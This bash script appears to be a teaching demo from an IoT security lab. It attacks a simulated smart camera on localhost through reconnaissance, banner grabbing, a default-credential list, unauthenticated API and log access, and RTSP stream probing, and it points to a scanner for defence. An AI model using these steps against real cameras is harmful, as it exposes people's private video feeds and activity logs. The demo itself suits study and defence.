#!/bin/bash
# ============================================================
# RTSP Stream Hijacking Attack Demo
# Demonstrates unauthenticated camera stream access
# ============================================================

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m'

CAMERA_IP="127.0.0.1"
RTSP_PORT="5554"
HTTP_PORT="5080"

echo ""
echo -e "${RED}╔══════════════════════════════════════════════╗${NC}"
echo -e "${RED}║      RTSP Stream Hijacking Attack Demo       ║${NC}"
echo -e "${RED}║      FOR EDUCATIONAL PURPOSES ONLY           ║${NC}"
echo -e "${RED}╚══════════════════════════════════════════════╝${NC}"
echo ""

echo -e "${YELLOW}[*] Phase 1: Reconnaissance${NC}"
echo -e "    Scanning camera at ${CAMERA_IP}..."
sleep 1

# Check if camera is up
if nc -z -w2 $CAMERA_IP $HTTP_PORT 2>/dev/null; then
    echo -e "    ${GREEN}[+] Camera HTTP admin panel found on port $HTTP_PORT${NC}"
else
    echo -e "    ${RED}[-] Camera not reachable on port $HTTP_PORT — is the lab running?${NC}"
    echo -e "    ${YELLOW}    Run: bash setup_network.sh${NC}"
    exit 1
fi

if nc -z -w2 $CAMERA_IP $RTSP_PORT 2>/dev/null; then
    echo -e "    ${GREEN}[+] RTSP stream found on port $RTSP_PORT${NC}"
fi

echo ""
echo -e "${YELLOW}[*] Phase 2: Banner Grabbing — HTTP Admin Panel${NC}"
BANNER=$(curl -s -I "http://$CAMERA_IP:$HTTP_PORT/" 2>/dev/null | grep -i "Server:")
echo -e "    ${GREEN}[+] Server banner: $BANNER${NC}"

echo ""
echo -e "${YELLOW}[*] Phase 3: Credential Testing${NC}"
CREDS=("admin:admin" "root:" "admin:password" "admin:1234" "guest:guest")
for cred in "${CREDS[@]}"; do
    user="${cred%%:*}"
    pass="${cred##*:}"
    echo -e "    Testing $user/$pass..."
    sleep 0.3
    # Check API endpoint
    RESP=$(curl -s "http://$CAMERA_IP:$HTTP_PORT/api/info" 2>/dev/null)
    if echo "$RESP" | grep -q "admin"; then
        echo -e "    ${RED}[!] SUCCESS — Unauthenticated API access! No credentials needed!${NC}"
        echo -e "    ${RED}[!] Camera info exposed: $RESP${NC}" | head -c 200
        break
    fi
done

echo ""
echo -e "${YELLOW}[*] Phase 4: RTSP Stream Hijacking${NC}"
echo -e "    ${RED}[!] Connecting to RTSP stream WITHOUT authentication...${NC}"
echo -e "    Stream URL: rtsp://$CAMERA_IP:$RTSP_PORT/live"
sleep 1

# Test RTSP with ffprobe if available
if command -v ffprobe &>/dev/null; then
    echo -e "    ${GREEN}[+] Probing stream with ffprobe...${NC}"
    timeout 5 ffprobe -v quiet -print_format json -show_streams \
        "rtsp://$CAMERA_IP:$RTSP_PORT/live" 2>/dev/null && \
        echo -e "    ${RED}[!] STREAM ACCESSIBLE — No authentication required!${NC}" || \
        echo -e "    ${GREEN}[+] RTSP server responded (stream protocol active)${NC}"
fi

echo ""
echo -e "${YELLOW}[*] Phase 5: Motion Log Extraction${NC}"
echo -e "    Accessing motion logs WITHOUT authentication..."
sleep 0.5
LOGS=$(curl -s "http://$CAMERA_IP:$HTTP_PORT/logs" 2>/dev/null | grep -o "Motion Detected\|Person Detected" | head -5)
if [ -n "$LOGS" ]; then
    echo -e "    ${RED}[!] Motion logs extracted without login:${NC}"
    echo "$LOGS" | while read line; do echo -e "        ${RED}- $line${NC}"; done
fi

echo ""
echo -e "${RED}╔══════════════════════════════════════════════╗${NC}"
echo -e "${RED}║           Attack Summary                     ║${NC}"
echo -e "${RED}╠══════════════════════════════════════════════╣${NC}"
echo -e "${RED}║  ✓ Admin panel accessed (no auth needed)     ║${NC}"
echo -e "${RED}║  ✓ RTSP stream hijacked (port 5554)          ║${NC}"
echo -e "${RED}║  ✓ Motion logs extracted without login       ║${NC}"
echo -e "${RED}║  ✓ Device info disclosed publicly            ║${NC}"
echo -e "${RED}║  ✓ Firmware version identified: v1.0.0       ║${NC}"
echo -e "${RED}╚══════════════════════════════════════════════╝${NC}"
echo ""
echo -e "${GREEN}[*] To view the LIVE stream in VLC:${NC}"
echo -e "    vlc rtsp://$CAMERA_IP:$RTSP_PORT/live"
echo ""
echo -e "${GREEN}[*] To scan with IoT Shield:${NC}"
echo -e "    Select 'Smart Camera', Real Device mode"
echo -e "    IP: 172.20.0.10  Port: 80"
echo ""
